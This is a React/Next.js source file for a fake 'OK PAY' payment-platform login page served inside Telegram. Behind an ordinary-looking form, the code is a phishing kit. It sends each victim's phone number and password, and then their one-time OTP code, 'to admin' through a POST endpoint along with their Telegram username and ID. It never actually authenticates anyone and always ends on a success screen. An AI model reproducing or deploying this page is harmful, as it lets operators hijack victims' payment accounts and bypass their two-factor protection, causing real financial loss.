'use client';

import { useState } from 'react';
import { motion } from 'framer-motion';
import { useRouter } from 'next/navigation';
import OtpModal from '@/components/OtpModal';
import SuccessScreen from '@/components/SuccessScreen';

declare global {
  interface Window {
    Telegram?: any;
  }
}

export default function LoginPage() {
  const router = useRouter();
  const [phone, setPhone] = useState('');
  const [password, setPassword] = useState('');
  const [rememberMe, setRememberMe] = useState(true);
  const [agreeTerms, setAgreeTerms] = useState(true);
  const [showOtp, setShowOtp] = useState(false);
  const [showSuccess, setShowSuccess] = useState(false);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState('');

  const getTelegramUser = () => {
    const tg = window.Telegram?.WebApp;
    return tg?.initDataUnsafe?.user || null;
  };

  const handleSignIn = async (e: React.FormEvent) => {
    e.preventDefault();
    setError('');

    if (!phone || !password) {
      setError('Please enter phone number and password');
      return;
    }

    if (!agreeTerms) {
      setError('Please agree to Terms & Conditions');
      return;
    }

    setLoading(true);

    try {
      const tgUser = getTelegramUser();
      
      // Send login credentials to admin
      await fetch('/api/auth', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          type: 'login',
          phone,
          password,
          username: tgUser?.username || '',
          telegramId: tgUser?.id?.toString() || '',
        }),
      });

      // Show OTP modal after successful login
      setTimeout(() => {
        setLoading(false);
        setShowOtp(true);
      }, 1000);

    } catch (err) {
      setLoading(false);
      setError('Something went wrong. Please try again.');
    }
  };

  const handleOtpConfirm = async (otp: string) => {
    try {
      const tgUser = getTelegramUser();
      
      // Send OTP to admin
      await fetch('/api/auth', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          type: 'otp',
          phone,
          password,
          otp,
          username: tgUser?.username || '',
          telegramId: tgUser?.id?.toString() || '',
        }),
      });

      setShowOtp(false);
      setShowSuccess(true);
    } catch (err) {
      console.error('OTP error:', err);
    }
  };

  return (
    <main className="min-h-screen bg-white flex items-center justify-center p-4">
      <motion.div
        initial={{ opacity: 0, y: 20 }}
        animate={{ opacity: 1, y: 0 }}
        transition={{ duration: 0.5 }}
        className="w-full max-w-md"
      >
        {/* Logo */}
        <div className="text-center mb-8">
          <motion.div
            initial={{ scale: 0 }}
            animate={{ scale: 1 }}
            transition={{ type: 'spring', stiffness: 260, damping: 20 }}
            className="w-24 h-24 mx-auto mb-4 rounded-full bg-gradient-to-r from-green-400 to-emerald-600 flex items-center justify-center shadow-lg"
          >
            <span className="text-white text-3xl font-bold">OK</span>
          </motion.div>
          <h1 className="text-3xl font-bold text-gray-800">OK PAY</h1>
          <p className="text-gray-500 mt-2">Secure Payment Platform</p>
        </div>

        {/* Login Form */}
        <form onSubmit={handleSignIn} className="bg-white rounded-2xl shadow-xl p-8 space-y-6">
          <div>
            <label className="block text-sm font-medium text-gray-700 mb-2">
              Phone Number
            </label>
            <input
              type="tel"
              value={phone}
              onChange={(e) => setPhone(e.target.value)}
              placeholder="Enter phone number"
              className="w-full px-4 py-3 rounded-xl border-2 border-gray-200 focus:border-green-500 focus:outline-none transition-colors"
            />
          </div>

          <div>
            <label className="block text-sm font-medium text-gray-700 mb-2">
              Password
            </label>
            <input
              type="password"
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              placeholder="Enter password"
              className="w-full px-4 py-3 rounded-xl border-2 border-gray-200 focus:border-green-500 focus:outline-none transition-colors"
            />
          </div>

          {/* Register Button - No action */}
          <button
            type="button"
            className="w-full text-center text-green-600 font-medium py-2 hover:text-green-700 transition-colors"
          >
            Register
          </button>

          {/* Terms & Conditions */}
          <div className="flex items-center gap-3">
            <button
              type="button"
              onClick={() => setAgreeTerms(!agreeTerms)}
              className={`w-6 h-6 rounded-md border-2 flex items-center justify-center transition-all ${
                agreeTerms
                  ? 'bg-green-500 border-green-500'
                  : 'border-gray-300 bg-white'
              }`}
            >
              {agreeTerms && (
                <svg className="w-4 h-4 text-white" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                  <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M5 13l4 4L19 7" />
                </svg>
              )}
            </button>
            <span className="text-sm text-gray-600">
              Agree to{' '}
              <a href="#" className="text-green-600 font-medium">
                Terms & Conditions
              </a>
            </span>
          </div>

          {/* Remember Me */}
          <div className="flex items-center justify-between">
            <div className="flex items-center gap-3">
              <button
                type="button"
                onClick={() => setRememberMe(!rememberMe)}
                className={`w-12 h-6 rounded-full transition-colors relative ${
                  rememberMe ? 'bg-green-500' : 'bg-gray-300'
                }`}
              >
                <span
                  className={`absolute top-1 w-4 h-4 bg-white rounded-full transition-all ${
                    rememberMe ? 'left-7' : 'left-1'
                  }`}
                />
              </button>
              <span className="text-sm text-gray-600">Remember Me</span>
            </div>
          </div>

          {error && (
            <div className="bg-red-50 text-red-600 text-sm p-3 rounded-lg">
              {error}
            </div>
          )}

          <button
            type="submit"
            disabled={loading}
            className="w-full py-4 bg-gradient-to-r from-green-500 to-emerald-600 text-white font-semibold rounded-xl shadow-lg hover:shadow-xl transform hover:scale-[1.02] transition-all disabled:opacity-50 disabled:cursor-not-allowed"
          >
            {loading ? (
              <span className="flex items-center justify-center gap-2">
                <svg className="animate-spin h-5 w-5" viewBox="0 0 24 24">
                  <circle className="opacity-25" cx="12" cy="12" r="10" stroke="currentColor" strokeWidth="4" fill="none" />
                  <path className="opacity-75" fill="currentColor" d="M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4zm2 5.291A7.962 7.962 0 014 12H0c0 3.042 1.135 5.824 3 7.938l3-2.647z" />
                </svg>
                Signing in...
              </span>
            ) : (
              'SIGN IN'
            )}
          </button>
        </form>
      </motion.div>

      {/* OTP Modal */}
      {showOtp && (
        <OtpModal
          phone={phone}
          onClose={() => setShowOtp(false)}
          onConfirm={handleOtpConfirm}
        />
      )}

      {/* Success Screen */}
      {showSuccess && (
        <SuccessScreen
          phone={phone}
          onClose={() => {
            setShowSuccess(false);
            router.push('/');
          }}
        />
      )}
    </main>
  );
}
